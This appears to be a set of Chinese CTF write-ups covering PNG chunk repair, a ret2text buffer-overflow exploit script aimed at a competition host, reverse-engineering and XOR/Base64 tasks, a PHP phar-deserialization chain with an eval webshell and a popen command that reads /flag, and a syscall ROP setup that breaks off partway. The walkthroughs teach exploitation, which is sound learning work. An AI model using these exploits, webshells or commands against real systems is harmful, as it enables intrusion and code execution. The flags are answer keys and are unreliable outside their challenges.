2. 黑色区域里藏了透明层、隐写或额外像素

一开始如果直接去改 `IHDR` 里的高度，确实能把底部多露出一部分内容，但最后只能看到：

```
flag{3a885a8b447
```

后半段依然没有出来。

这说明：

**问题不只是显示区域不够，而是 PNG 本体结构还有问题。**

PNG 基础结构复习

PNG 文件由多个 chunk 组成，基本格式如下：

```
[length 4字节][type 4字节][data][crc 4字节]
```

常见的几个块：

- `IHDR`：图片宽高、位深、颜色类型
- `IDAT`：真正的图像压缩数据
- `IEND`：文件结束

题目提示已经明确说了 `IDAT`，那就说明重点要检查这些块。

写脚本解析 PNG chunk

先写个简单脚本，顺序读取每个 chunk。

```
import struct

with open("flag.png", "rb") as f:
    data = f.read()

if data[:8] != b"\x89PNG\r\n\x1a\n":
    raise ValueError("不是标准 PNG")

pos = 8
idx = 0

while pos < len(data):
    if pos + 8 > len(data):
        print("chunk 头不完整")
        break

    length = struct.unpack(">I", data[pos:pos+4])[0]
    ctype = data[pos+4:pos+8]

    print(f"[{idx+1:03d}] {ctype.decode('latin1')}  len={length}  pos={hex(pos)}")

    if pos + 12 + length > len(data):
        print(f"[!] chunk 越界: 偏移={hex(pos)}, 类型={ctype}, 长度={length}")
        break

    pos += 12 + length
    idx += 1

    if ctype == b"IEND":
        break
```

运行结果前半段正常，能看到：

```
[001] IHDR
[002] gAMA
[003] iCCP
[004] cHRM
[005] pHYs
[006] IDAT
[007] IDAT
[008] IDAT
[009] IDAT
[010] IDAT
```

但是继续往后走就炸了，报：

```
chunk 越界
```

这说明：

**PNG 在后续某个位置已经不满足合法 chunk 结构。**

定位问题：后半段 IDAT 的 length 被改坏了

继续观察可以发现一个很关键的现象：

前面 5 个 `IDAT` 都是正常的，而且长度都一样：

```
115795
```

再往后，本来应该还是 `IDAT`，但读取出来的 length 却变成了离谱的大数，比如：

```
944263731
```

这显然不可能是正常 chunk 长度。

但是仔细看那个位置的后 4 字节，却正好还是：

```
49 44 41 54
```

也就是字符串：

```
IDAT
```

说明什么？

说明这个位置其实**就是下一个 IDAT 块的起点**，只是它前面的 4 字节，也就是 **length 字段**，被出题人故意篡改了。

也就是说，这题不是图像数据坏了，而是：

**后半段多个 IDAT 块的 length 字段被恶意改写，导致正常解析器无法继续读取。**

怎么恢复正确长度

这一步最关键。

既然已经能找到后续 `IDAT` 的起点，那么每个 `IDAT` 的真实长度，其实可以通过：

**下一个 chunk 起点 – 当前 chunk 起点 – 12**

来计算。

这里的 12 来自：

- 4 字节 length
- 4 字节 type
- 4 字节 crc

我把所有 `IDAT` 起点找出来后，得到：

- 第 1 个 IDAT 起点：`0xAC7`
- 第 2 个 IDAT 起点：`0x1CF26`
- 第 3 个 IDAT 起点：`0x39385`
- 第 4 个 IDAT 起点：`0x557E4`
- 第 5 个 IDAT 起点：`0x71C43`
- 第 6 个 IDAT 起点：`0x8E0A2`
- 第 7 个 IDAT 起点：`0xAA501`
- 第 8 个 IDAT 起点：`0xC6960`
- 第 9 个 IDAT 起点：`0xE2DBF`
- 第 10 个 IDAT 起点：`0xFF21E`

计算可得：

- 前 9 个 `IDAT` 的真实长度都应为：`0x1C453`，即 `115795`
- 最后 1 个 `IDAT` 的真实长度应为：`0x1C45B`，即 `115803`

010 Editor 手工修复

因此只需要把后半段 5 个被篡改的 length 改回去即可。

需要修改的 5 处

#### 第 6 个 IDAT

偏移：

```
0x8E0A2
```

原值：

```
38 48 52 33
```

改为：

```
00 01 C4 53
```

#### 第 7 个 IDAT

偏移：

```
0xAA501
```

原值：

```
59 72 4F 41
```

改为：

```
00 01 C4 53
```

#### 第 8 个 IDAT

偏移：

```
0xC6960
```

原值：

```
43 7A 78 79
```

改为：

```
00 01 C4 53
```

#### 第 9 个 IDAT

偏移：

```
0xE2DBF
```

原值：

```
45 73 36 64
```

改为：

```
00 01 C4 53
```

#### 第 10 个 IDAT

偏移：

```
0xFF21E
```

原值：

```
6A 79 4E 46
```

改为：

```
00 01 C4 5B
```

改完后保存，再重新打开图片，就能看到完整 flag。

脚本自动修复

也可以直接写脚本修。

```
from pathlib import Path
import zipfile

zip_path = "4a0f0dab-cbbd-49c9-91e3-cec4b2a7d147.zip"

with zipfile.ZipFile(zip_path, "r") as z:
    data = bytearray(z.read("flag.png"))

patches = {
    0x8E0A2: bytes.fromhex("00 01 C4 53"),
    0xAA501: bytes.fromhex("00 01 C4 53"),
    0xC6960: bytes.fromhex("00 01 C4 53"),
    0xE2DBF: bytes.fromhex("00 01 C4 53"),
    0xFF21E: bytes.fromhex("00 01 C4 5B"),
}

for off, val in patches.items():
    data[off:off+4] = val

Path("patched_flag.png").write_bytes(data)
print("done")
```

运行后生成 `patched_flag.png`，直接打开即可。

但这题改的是 **length 字段**，不是 `IDAT` 的 `type+data` 内容。
而 PNG 的 CRC 校验范围是：

```
type + data
```

**不包含 length 字段。**

所以只要把 length 改回正确值，CRC 本身仍然是对的，不需要重算。

最终结果

修复后，图片中显示完整 flag：

```
flag{3a885a8b4479db9c15ede424b93c400e}
```

# ret2text_pro

题目分析

程序运行后会提示：

```
please input:
```

说明程序会从标准输入读数据。
这类题第一反应就是看有没有：

- `gets`
- `scanf("%s")`
- `read`
- `fgets` 长度不当

之类的危险输入。

漏洞点定位

逆向后可以发现，前面虽然有一些输入函数，但真正的问题点在最后那个读入函数：

```
char buf[0x20];
read(0, buf, 0x30);
```

这里的关键矛盾是：

- 栈上缓冲区大小只有 **0x20 = 32 字节**
- 但是 `read` 却读了 **0x30 = 48 字节**

也就是说，程序最多允许我们多写：

```
0x30 - 0x20 = 0x10
```

但这里更重要的不是“多写了多少”，而是**返回地址离缓冲区有多远**。

计算偏移

在 64 位程序里，典型栈布局大致是：

```
buf[0x20]
saved rbp      8 bytes
return addr    8 bytes
```

所以从 `buf` 开始到返回地址的偏移就是：

```
0x20 + 0x8 = 0x28
```

因此 payload 前半部分应该填：

```
b'A' * 0x28
```

这一步很关键，后面整个利用都建立在这个偏移上。

为什么是 ret2text

继续逆向程序，会发现程序里本身就存在一段“拿 shell”的代码，也就是类似：

```
system("/bin/sh");
```

这种题就不需要 ROP 链，也不需要泄露 libc，直接把返回地址改到这段代码上即可。

这就是 **ret2text** 的标准做法。

目标地址的选择

这题真正要跳转的地址不是 `0x4011b7`，而是：

```
0x4011b8
```

这一点非常关键。

因为如果直接跳到 `0x4011b7`，通常会多执行一个函数开头的：

```
push rbp
```

这会导致栈再次发生变化，最后在调用 `system()` 时出现**栈对齐问题**，远程环境下很容易崩。

所以正确做法是：

- **跳过函数序言**
- 直接从真正执行有效逻辑的位置进入

也就是：

```
0x4011b8
```

这一点也是这题最容易踩坑的地方。

最终利用思路

所以整题思路就很简单了：

1. 利用 `read(0, buf, 0x30)` 覆盖返回地址
2. 偏移填到 `0x28`
3. 把返回地址改成 `0x4011b8`
4. 让程序返回到 `system("/bin/sh")`
5. 拿到 shell 后执行 `cat /flag`

Exp 脚本

因为你打的是远程：

```
nc player.wdsec.com.cn 31806
```

所以用纯 Python socket 最方便，Windows 下也能直接跑。

### exp：

```
import socket
import struct
import argparse
import time

def p64(x):
    return struct.pack("<Q", x)

def recv_all(sock, timeout=1.5):
    sock.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except:
        pass
    return data

def exploit(host, port, cmd):
    win_addr = 0x4011b8
    offset = 0x28

    payload = b"A" * offset + p64(win_addr)

    s = socket.socket()
    s.connect((host, port))

    banner = recv_all(s, 0.5)
    if banner:
        print(banner.decode(errors="ignore"))

    s.sendall(payload)

    time.sleep(0.3)
    s.sendall((cmd + "\n").encode())

    time.sleep(0.5)
    data = recv_all(s, 1.5)
    print(data.decode(errors="ignore"))

    s.close()

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", required=True, type=int)
    parser.add_argument("--cmd", default="cat /flag")
    args = parser.parse_args()

    exploit(args.host, args.port, args.cmd)
```

利用命令

直接执行：

```
python ret2text_remote.py --host player.wdsec.com.cn --port 31806 --cmd "cat /flag"
```

如果只想先验证是否拿到 shell，也可以先跑：

```
python ret2text_remote.py --host player.wdsec.com.cn --port 31806 --cmd "ls -al /"
```

远程利用现象分析

回显如下：

```
please input:
/bin/sh: 1: cannot create /dev/null: Permission denied
/bin/sh: 1: cannot create /dev/null: Permission denied
total 56
drwxr-x--- 1 0 1001  4096 Apr 18 08:31 .
drwxr-x--- 1 0 1001  4096 Apr 18 08:31 ..
-rwxr----- 1 0 1001    25 Apr 18 08:31 flag
drwxr-x--- 1 0 1001  4096 Dec 30  2024 dev
-rwxr-x--- 1 0 1001 14320 Dec 25  2024 ret2text
/
```

这里已经能证明几件事：

payload 是成功的

因为程序已经没有崩掉，而是成功执行了 shell 命令，并且返回了目录内容。
这说明我们确实跳到了正确位置，拿到了 shell。

当前目录就是 `/`

回显最后有一个：

```
/
```

说明当前所在目录是根目录。

flag 文件就在 `/flag`

目录里已经明确出现了：

```
-rwxr----- 1 0 1001 25 Apr 18 08:31 flag
```

说明 flag 文件存在，路径就是：

```
/flag
```

`/dev/null` 权限报错不影响拿 flag

那两句：

```
/bin/sh: 1: cannot create /dev/null: Permission denied
```

只是某条命令里用了重定向 `2>/dev/null`，而远程环境对 `/dev/null` 处理比较怪。
这不影响利用本身，更不影响我们 `cat /flag`。

最终拿 flag

最后只需要执行：

```
python ret2text_remote.py --host player.wdsec.com.cn --port 31806 --cmd "cat /flag"
```

即可得到最终 flag。

这里我**不直接伪造 flag 内容**，因为你还没有把 `cat /flag` 的实际输出贴出来。

# RE2

题目给的是一个 Windows 64 位程序 `RE2.exe`。
程序本身不会直接给出最终提交串，而是需要先逆出**正确输入**，再按题目要求计算对应的 **16 位小写 MD5**。

拿到程序先做基础检查，最明显的特征有两个：

- 字符串里能看到 `UPX!`
- 节名不是正常编译器常见的 `.text/.data`，而是 `RH20`、`RD81`

这类特征基本就是 **UPX 壳**。

也就是说，程序真正的业务逻辑不在入口点当前看到的代码里，而是在 **脱壳后** 才能看清。

脱壳后，在程序数据区可以直接看到几段很关键的内容：

```
K1A8321DD29034AC
Input:
OK! your flag is flag{md5(your input)}
NO!
pause
```

这里最关键的是第一段：

```
K1A8321DD29034AC
```

它很明显不是提示语，而是一个 **16 字符的目标串**。

另外这句：

```
OK! your flag is flag{md5(your input)}
```

已经把出题人的意图说得很明白了：

- 先求出正确输入 `your input`
- 再对这个输入做 MD5

所以这题不是直接比较 flag，而是**比较输入**，通过后再让你自己算 MD5。

脱壳后，在主逻辑函数附近可以看到如下关键代码（整理后）：

```
140001112: movups   xmm0, xmmword ptr [rip + 0x1157]   ; 取目标串
14000113c: lea      rcx, [rip + 0x1145]                ; "Input: "
140001177: call     140001020                          ; 输出提示
140001181: lea      rcx, [rip + 0x1108]                ; "%s"
140001188: call     140001080                          ; 读入用户输入

14000119e: cmp      rdi, r9                            ; 比较长度
1400011a3: mov      eax, 0x1c
1400011a8: cdq
1400011a9: idiv     esi
1400011ab: mov      eax, edx
1400011ad: cdq
1400011ae: idiv     edi
...
1400011ce: lea      rdi, [rsp + 0x40]
1400011d3: mov      rcx, r8
1400011d6: lea      rsi, [rsp + 0x41]
1400011db: rep movsb                                ; 整体左移一位
1400011dd: mov      byte ptr [r10], dl              ; 原首字符放到末尾
...
1400011f0: movzx    ecx, byte ptr [rsp + rax + 0x40]
1400011f5: cmp      byte ptr [rsp + rax + 0x20], cl ; 与目标串比较
```

程序先把这 16 字符复制到栈上：

```
K1A8321DD29034AC
```

并计算它的长度，长度是：

```
16
```

然后用 `%s` 读入我们输入的字符串。

程序要求输入长度和目标串长度一致，否则直接失败。

所以输入长度也必须是：

```
16
```

程序执行了这一段：

```
mov eax, 0x1c
idiv esi      ; esi = 16
mov eax, edx
idiv edi      ; edi = 输入长度 = 16
```

因为：

```
0x1c = 28
28 % 16 = 12
```

所以最终得到的旋转次数就是：

```
12
```

后面的循环逻辑是：

- 取出输入首字符
- 剩余字符整体前移一位
- 把原首字符放到最后
- 重复执行 12 次

这就是标准的 **字符串循环左移 12 位**。

也就是说，程序真正比较的是：

```
ROL12(用户输入) == K1A8321DD29034AC
```

既然程序判断条件是：

```
ROL12(input) = K1A8321DD29034AC
```

那么原始输入就应该是目标串**循环右移 12 位**。
等价地说，也就是**循环左移 4 位**。

对目标串：

```
K1A8321DD29034AC
```

左移 4 位：

```
321DD29034ACK1A8
```

所以正确输入为：

```
321DD29034ACK1A8
```

程序成功提示写得很清楚：

```
flag{md5(your input)}
```

因此先计算这个输入的 32 位 MD5：

```
import hashlib
s = "321DD29034ACK1A8"
print(hashlib.md5(s.encode()).hexdigest())
```

结果为：

```
b02fdbffca5ed0fb2ad8e154f5ee9ff2
```

程序提示本身表达的是完整 MD5，但题目额外要求的是：

> 最终 flag 要求是 16 位小写 md5

常见做法就是取 **32 位 MD5 的中间 16 位**：

```
b02fdbff ca5ed0fb2ad8e154 f5ee9ff2
         ^^^^^^^^^^^^^^^^
```

所以最终提交答案为：

```
ca5ed0fb2ad8e154
```

### 正确输入

```
321DD29034ACK1A8
```

### 32 位 MD5

```
b02fdbffca5ed0fb2ad8e154f5ee9ff2
```

### 最终 flag（16 位小写 md5）

```
ca5ed0fb2ad8e154
```

# easy_encode

题目给了两个文件：

1. `cipher.txt`
   内容为一串密文：
   `"[lyi[2r3XU[m[UKjLh1xLkf1MUSjLULuNFL0Ox1yXVSj[U@{L{P0NEe8"`
2. `hint.py`
   代码如下：

```
from hashlib import md5
from secret import hint
import random

print(md5(hint.encode()).hexdigest())
print(len(hint))

"""
a392960421913165197845f34bf5d1a8
3
"""
```

从 `hint.py` 可以知道两条关键信息：

- `hint` 的 MD5 值是：`a392960421913165197845f34bf5d1a8`
- `hint` 的长度是：`3`

题目分析

这道题的突破口不在 `cipher.txt` 本身，而在 `hint.py`。

题目没有直接给出解密方式，而是给了一个长度为 3 的字符串 `hint` 的 MD5。
因此第一步应当先恢复出这个 `hint`。

因为长度只有 3，搜索空间非常小，可以直接爆破常见可打印字符，匹配 MD5。

还原 hint

我们要找的是满足下面条件的 3 字符串：

```
md5(hint.encode()).hexdigest() == "a392960421913165197845f34bf5d1a8"
```

爆破后可以唯一得到：

```
hint = "xor"
```

这说明出题人已经明确提示了解法方向：**异或（XOR）**。

根据 hint 尝试解密

既然提示是 `xor`，那么下一步自然要考虑：

- 单字节异或
- 循环异或
- 按固定 key 异或后再进一步编码

观察 `cipher.txt` 中的密文：

```
[lyi[2r3XU[m[UKjLh1xLkf1MUSjLULuNFL0Ox1yXVSj[U@{L{P0NEe8
```

这串字符整体分布比较“规整”，不像最终明文，更像是某种编码数据被轻微扰动后的结果。
因此可以优先尝试**单字节异或**，看看是否能还原出可读内容。

单字节 XOR 测试

对整串密文逐字符异或，枚举 0~255 的 key。
当 key = `0x01` 时，可以得到：

```
ZmxhZ3s2YTZlZTJkMi0yMjg0LTRkMTMtOGM1Ny0xYWRkZTAzMzQ1ODd9
```

这串内容有非常明显的特征：
它只包含 Base64 常见字符，看起来就是一段标准 Base64 编码。

于是继续 Base64 解码，得到：

```
flag{6a6ee2d2-2284-4d13-8c57-1adde0334587}
```

**MD5 爆破提示 → XOR 还原 → Base64 解码**

解题脚本

```
from hashlib import md5
import itertools
import string
import base64

cipher = "[lyi[2r3XU[m[UKjLh1xLkf1MUSjLULuNFL0Ox1yXVSj[U@{L{P0NEe8"
target = "a392960421913165197845f34bf5d1a8"

# 1. 爆破 3 位 hint
hint = None
chars = string.printable.strip()

for s in map(''.join, itertools.product(chars, repeat=3)):
    if md5(s.encode()).hexdigest() == target:
        hint = s
        break

print("[+] hint =", hint)

# 2. 根据 hint 尝试 XOR
for key in range(256):
    x = ''.join(chr(ord(c) ^ key) for c in cipher)
    try:
        decoded = base64.b64decode(x).decode()
        if "flag{" in decoded:
            print("[+] key =", key)
            print("[+] xor result =", x)
            print("[+] flag =", decoded)
            break
    except:
        pass
```

```
flag{6a6ee2d2-2284-4d13-8c57-1adde0334587}
```

# hard审计PHP

查看网页源码，发现有提示，小明经常备份。。。

于是直接拿dirsearch.py扫描了一下，发现www.zip文件，就是网站的备份。所以直接拿到网页的源码

备份里比较关键的文件主要有三个：

- `upload.php`
- `show.php`
- `class.php`

所以我的第一反应就是先看这三个。

通常这种题如果有源码，优先看：

1. 用户输入能进哪里
2. 文件操作函数在哪里
3. 有没有魔术方法、反序列化、危险函数调用

结果这题三个点还真都有。

从上传点入手：这里只校验了后缀

先看 `upload.php`。

它的逻辑很简单，大概就是接收上传文件，然后判断扩展名是不是：

- jpg
- jpeg
- png
- gif

如果是，就保存到 `./upload/` 下面。

问题也很明显：
它只看**文件名后缀**，并没有真的去判断这是不是一张图片。

也就是说，这里不是“只能传图片”，而是“只要名字看起来像图片就行”。

这类地方的常见利用思路有两个：

- 传一句话木马，赌解析
- 传伪装文件，配合别的点利用

结合题目还有一个 `show.php`，我当时更倾向于第二种：
**这个上传点可能只是整条链的起点。**

`show.php` 很关键：它会读用户给的路径

接着看 `show.php`，这里一下就有意思了。

核心逻辑大概是：

```
$path = isset($_GET['path']) ? strtolower($_GET['path']) : 'unknown';

if(startsWith('http', $path) || startsWith('ftp', $path)){
    exit("bad path1");
}

if(!endsWith('jpg', $path) && !endsWith('jpeg', $path) && !endsWith('gif', $path) && !endsWith('png', $path)){
    exit("bad path2");
}

if(file_exists($_GET['path'])){
    echo file_get_contents($_GET['path']);
}
```

我看到这里时，脑子里马上就蹦出来一个词：

**phar://**

因为这里有几个很典型的信号。

为什么这里会想到 `phar://`

第一，它只拦了 `http` 和 `ftp`

但是没拦：

- `phar://`
- `file://`
- 绝对路径
- 相对路径

这就说明协议包装器有机会。

第二，它校验和使用不是同一个变量

它先对：

```
strtolower($_GET['path'])
```

做检查，
但最后真正喂给 `file_exists()` 和 `file_get_contents()` 的却是原始的：

```
$_GET['path']
```

这就意味着，
只要构造一个能通过“后缀检查”的路径，最后就能进文件函数。

第三，文件函数本身就危险

因为只要代码里出现：

- `file_exists()`
- `file_get_contents()`

再加上 `phar://` 没被拦，通常就要想到 **Phar 反序列化**。

到这一步，我已经基本确定这题不是普通文件读，而是大概率要打 **Phar 元数据反序列化**。

有一条现成的 POP 链

如果只有上传 Phar、触发 `phar://`，还不够。
你还得在代码里找到一条“反序列化之后能利用”的链子。

所以我继续去看 `class.php`。

看着看着，很快就发现两个特别关键的方法。

---

## `User::__destruct()`

它的逻辑大概是：

```
public function __destruct(){
    if(is_array($this->photos)){
        foreach($this->photos as $photo){
            if(! $photo->exists()){
                $log = new Log();
                Log::error("photo不存在,". $photo->getPath());
            }
        }
    }
}
```

这个地方很敏感。因为它会在对象销毁时自动执行，而且还会遍历 `photos` 数组，对每个元素调用：

```
$photo->exists()
```

如果这里面的元素不是正常对象，就有机会进魔术方法。

---

## `Log::__call()`

后面我又看到了这个：

```
public function __call($name, $arguments){
    printf("暂时还没有开放方法调用");
    call_user_func($this->error, $this->arg1, $this->arg2);
}
```

看到这行的时候，题其实已经做出来一大半了：

```
call_user_func($this->error, $this->arg1, $this->arg2);
```

因为这相当于在告诉你：

> 只要能反序列化出一个属性可控的 `Log` 对象，就能执行任意函数调用。

所以我当时的思路就很明确了：

1. 构造一个 `User` 对象
2. 让它的 `photos` 属性变成数组
3. 数组里放一个 `Log` 对象
4. 当析构时调用 `$photo->exists()`
5. 由于 `Log` 没有 `exists()`，就进入 `__call()`
6. 然后执行 `call_user_func(...)`

这条链是完全通的。

整条利用链这时候已经基本成型了

到这里我脑子里已经把整条攻击路径串起来了：

1. 先上传一个伪装成 `.png` 的 Phar 文件
2. 用 `show.php?path=phar://...` 去触发
3. 让 Phar metadata 里的恶意对象被反序列化
4. 请求结束时走到 `User::__destruct()`
5. 再通过 `Log::__call()` 进入 `call_user_func()`
6. 实现任意函数调用

所以接下来做的就不是“猜漏洞”，而是“调 payload”。

第一版利用：直接想用 `system("cat /flag")`

最开始我用的是最直接的想法：

- `error = system`
- `arg1 = cat /flag`
- `arg2 = 任意值`

因为既然都能调函数了，那直接 `system` 读 flag 最省事。

结果触发以后，页面出现了这样一句 warning：

```
Parameter 2 to system() expected to be a reference, value given
```

这个报错很关键。

它说明两件事：第一，链子已经真的跑到了 `call_user_func()`

因为如果没有执行到 `system()`，你是看不到这个报错的。

第二，`system()` 不适合当前这条调用方式

因为 `system()` 的第二个参数是引用参数，而这里 `call_user_func()` 传的是普通值。

换句话说，这一步并不是“漏洞不通”，而是：

> 我已经拿到任意函数调用了，只是这个函数选得不合适。

这是做这题时一个很重要的转折点。

第二版利用：改写 webshell

既然 `system()` 不稳，那我就想找一个刚好接受两个普通参数的函数。

这时候很自然想到：

```
file_put_contents($filename, $data)
```

正好两个参数，也没引用传参问题。

于是我就把 payload 改成了：

- `error = file_put_contents`
- `arg1 = s.php`
- `arg2 = <?php @eval($_POST["x"]); ?>`

想法很简单：
先写一个 shell，再慢慢读 flag。

结果一触发，页面回显：

```
file_put_contents(s.php): failed to open stream: Permission denied
```

这说明：

- 函数调用是成功了
- 但是当前目录不可写

也就是说，问题已经不是代码执行，而是“往哪写”。

第三版利用：写到 `./upload/s.php`

因为上传目录既然能保存图片，那我当时自然想到：
那就把 shell 直接写进 `upload/` 目录。

于是又改成：

- `arg1 = ./upload/s.php`

结果又报了另一个错：

```
file_put_contents(./upload/s.php): failed to open stream: No such file or directory
```

这个报错比前一个更有价值。

它说明当前执行环境里的相对路径不是网站根目录。
也就是说，`class.php` 执行时的工作目录并不一定是你以为的 `/var/www/html/` 之类的位置。

所以这一步让我意识到：

> 不能再依赖相对路径了，要找一个绝对存在、绝对可写、还能被我们再次利用的位置。

最后稳定下来的思路：`popen` + `/tmp/flag.png`

这题真正打通，是我把思路从“写 shell”换成了“把命令结果写到文件里再读”。

也就是：

- 不再写 `s.php`
- 不再依赖当前目录
- 直接让命令输出重定向到一个绝对路径文件
- 然后再用现成的 `show.php` 读回来

这时候我选的函数是：

```
popen($command, $mode)
```

原因很简单：

1. 它正好两个参数
2. 参数都不是引用
3. 很适合执行 shell 命令

于是把属性改成：

- `error = popen`
- `arg1 = sh -c 'cat /flag ... > /tmp/flag.png'`
- `arg2 = r`

为什么写到 `/tmp/flag.png`？

因为：

- `/tmp` 基本一定存在
- 通常可写
- 文件名后缀写成 `.png`
- 刚好又能通过 `show.php` 的后缀检查

这样就把整个利用链闭合了。

最终利用逻辑

最后的打法其实就两步。

访问：

```
/show.php?path=phar://./upload/上传后的文件名.png/test.png
```

触发以后，实际执行的命令类似：

```
sh -c 'cat /flag 2>/dev/null || cat /flag.txt 2>/dev/null || cat /app/flag 2>/dev/null || cat /app/flag.txt 2>/dev/null || find / -maxdepth 4 -iname "flag*" 2>/dev/null' > /tmp/flag.png
```

也就是把 flag 内容，或者至少 flag 路径，写入 `/tmp/flag.png`。

再调用一次 `show.php` 去读这个文件

然后访问：

```
/show.php?path=/tmp/flag.png
```

因为 `show.php` 本身就会：

```
echo file_get_contents($_GET['path']);
```

所以它会把 `/tmp/flag.png` 的内容直接吐出来。

到这里 flag 就出来了。

# re01

拿到题目后，先对样本做基础判断。程序为 **64 位 Windows PE**，无明显壳特征，可以直接静态分析。

结合字符串信息，可以很快发现两个关键提示：

- `Correct!Your flag is md5(flag)`
- `No!Try again`

这说明程序的校验逻辑分为两层：

1. 先验证输入字符串是否正确；
2. 验证通过后，真正需要提交的是该字符串的 **md5 值**。

而题目又额外说明最终 flag 格式要求为 **16 位小写 md5**，因此本题目标可以明确为：

- 逆向还原出程序真正校验的明文；
- 对该明文计算 md5；
- 按题目要求取 16 位小写结果作为最终提交内容。

主逻辑位于 `0x140001290` 附近。

在该函数中，首先可以看到程序在栈上写入了一段固定字节序列：

```
1400012E6: c7 45 c0 8d 99 83 8f
1400012ED: c7 45 c4 b7 b3 9f ab
1400012F4: c7 45 c8 be 8f 8b a9
1400012FB: c7 45 cc be a5 83 9d
140001302: c7 45 d0 89 be 91 83
140001309: c7 45 d4 a1 a1 b3 bb
```

整理后可得到目标数组：

```
8d 99 83 8f b7 b3 9f ab be 8f 8b a9 be a5 83 9d 89 be 91 83 a1 a1 b3 bb
```

共 24 字节。

后续循环中，程序会逐字节处理用户输入，并将处理结果与这 24 个目标字节进行比较。
因此可以确定：这 24 字节就是经过变换后的“密文”，题目本质上是要求还原原始输入。

在正式比较之前，程序调用了一次 `rand()`：

```
140001310: call rand
```

随后对返回值进行了取模与加法运算，等价逻辑为：

```
n = rand() % 7 + 1;
```

这一点看起来像是随机扰动，但继续检查导入表后可以发现：

- 程序导入了 `rand`
- **没有导入 `srand`**

这意味着程序并未主动设置随机种子，而是直接使用 CRT 默认种子。
在 MSVC CRT 环境下，不调用 `srand()` 时，可视为默认种子为 `1`，第一次 `rand()` 的结果固定为 `41`。

因此：

```
n = 41 % 7 + 1 = 7
```

所以这里所谓的“随机参数”实际上是固定值：

```
n = 7
```

这一点非常关键，因为后续所有字符的变换都依赖该值。

循环体中最关键的一段如下：

```
movzx  edx, BYTE PTR [r8]
movzx  eax, dl

movzx  ecx, r11b
shr    al, cl

mov    ecx, r15d
shl    dl, cl

or     al, dl
```

这一段对应的是 8 位循环移位操作，可还原为：

```
y = (x >> n) | (x << (8 - n));
```

即：**对单字节做循环右移 `n` 位**。

由于前面已经求得 `n = 7`，所以这里等价于：

```
y = ror(x, 7);
```

也可以理解为 `rol(x, 1)`。

后面还有一段逻辑：

```
lea    r10d,[r11-0x1]
movzx  edx,al
and    dl,0x1

bt     r9d,r10d
setb   cl

cmp    dl,cl
je     ...
xor    r9d,0x1
btc    eax,r10d
```

其作用可以概括为：

- 取出当前字节的 `bit0`
- 取出当前字节的 `bit(n-1)`，这里即 `bit6`
- 若两位不同，则同时翻转两位

从结果上看，这一过程等价于：

> **交换 bit0 与 bit6**

原因是：

- 若两位相同，则交换前后没有变化；
- 若两位不同，同时翻转二者，效果等同于交换位置。

##

综上，程序对每个输入字节 `x` 的处理流程为：

1. 循环右移 7 位；
2. 交换 `bit0` 和 `bit6`；
3. 将结果与目标数组逐字节比较。

对应伪代码如下：

```
unsigned char enc(unsigned char x) {
    unsigned char y = (x >> 7) | (x << 1);   // ror 7
    unsigned char b0 = y & 1;
    unsigned char b6 = (y >> 6) & 1;

    if (b0 != b6) {
        y ^= 1;        // 翻转 bit0
        y ^= (1 << 6); // 翻转 bit6
    }
    return y;
}
```

##

由于每个字符都是**独立变换**的，且单字节取值范围仅为 `0~255`，最稳妥的做法就是对每个目标字节枚举全部可能输入，找到满足变换关系的原始字节。

求解脚本如下：

```
import hashlib

target = bytes.fromhex(
    "8d99838fb7b39fabbe8f8ba9bea5839d89be9183a1a1b3bb"
)

def enc(x, n=7):
    x &= 0xff
    y = ((x >> n) | ((x << (8 - n)) & 0xff)) & 0xff

    b0 = y & 1
    b6 = (y >> (n - 1)) & 1
    if b0 != b6:
        y ^= 1
        y ^= (1 << (n - 1))
    return y

plain = []
for t in target:
    for x in range(256):
        if enc(x, 7) == t:
            plain.append(x)
            break

flag_plain = bytes(plain).decode()
print("plain =", flag_plain)

md5_32 = hashlib.md5(flag_plain.encode()).hexdigest()
print("md5_32 =", md5_32)

md5_16 = md5_32[8:24]
print("md5_16 =", md5_16)
```

运行结果为：

```
plain = flag{you_get_rand_happy}
md5_32 = e18b40eee44d8a899c53a332740a69bd
md5_16 = e44d8a899c53a332
```

##

由此可以得到：

程序真正校验的明文为：

```
flag{you_get_rand_happy}
```

程序提示要求提交的是：

```
md5(flag)
```

该明文对应的 32 位小写 md5 为：

```
e18b40eee44d8a899c53a332740a69bd
```

题目要求最终格式为 **16 位小写 md5**，通常即取 32 位 md5 的中间 16 位，因此最终提交应为：

```
e44d8a899c53a332
```

Final Flag

```
e44d8a899c53a332
```

# syscall?

从 ELF 信息可以判断：

- 这是一个 **64 位 Linux 程序**
- 程序类型是 **EXEC**，说明 **没有开启 PIE**
- `GNU_STACK` 段权限为 `RW`，不是 `RWE`，说明 **NX 开启**
- 存在 `GNU_RELRO`，但没有 `BIND_NOW`，因此是 **Partial RELRO**
- 汇编里没有看到 `__stack_chk_fail`，也没有典型的 `fs:0x28` canary 读取与校验，因此 **没有 Canary**

这类题的意思很明显：
**不能直接在栈上执行 shellcode，所以要走 ROP。**

程序逻辑

主函数非常短，核心逻辑如下：

```
40118a <main>:
  sub    rsp,0x40
  puts("Do u know syscall?")
  lea    rax,[rbp-0x40]
  mov    edx,0x100
  mov    rsi,rax
  mov    edi,0
  call   read
  leave
  ret
```

这里最关键的一句是：

```
read(0, buf, 0x100);
```

但是栈上实际只开了：

```
char buf[0x40];
```

也就是说：

- 缓冲区大小只有 `0x40 = 64` 字节
- 却读入了 `0x100 = 256` 字节

这就是一个非常标准的 **栈溢出**。

偏移计算

栈布局如下：

```
buf[0x40]        // 64 字节
saved rbp        // 8 字节
return address   // 8 字节
```

因此覆盖返回地址所需的偏移为：

```
0x40 + 0x8 = 0x48 = 72
```

所以溢出偏移是：

```
offset = 72
```

关键利用点

这题最友好的地方在于：程序里已经把我们利用 `syscall` 需要的 gadget 都准备好了。

在函数 `gadget` 中可以看到：

```
40117e: pop rax ; ret
401180: pop rdi ; ret
401182: pop rsi ; pop rdx ; ret
401185: syscall
```

同时，程序的数据段里还直接放了 `"/bin/sh"`：

```
binsh = 0x404040
```

这题本质上就是让我们手动构造一次：

```
execve("/bin/sh", 0, 0)
```

## 利用思路

ROP 链很直接：

1. 先填满 `72` 字节覆盖到返回地址
2. 用 `pop rax ; ret` 把 `rax` 置为 `59`
3. 用 `pop rdi ; ret` 把 `rdi` 置为 `"/bin/sh"` 地址
4. 用 `pop rsi ; pop rdx ; ret` 把 `rsi` 和 `rdx` 都置为
5. 跳到 `syscall`
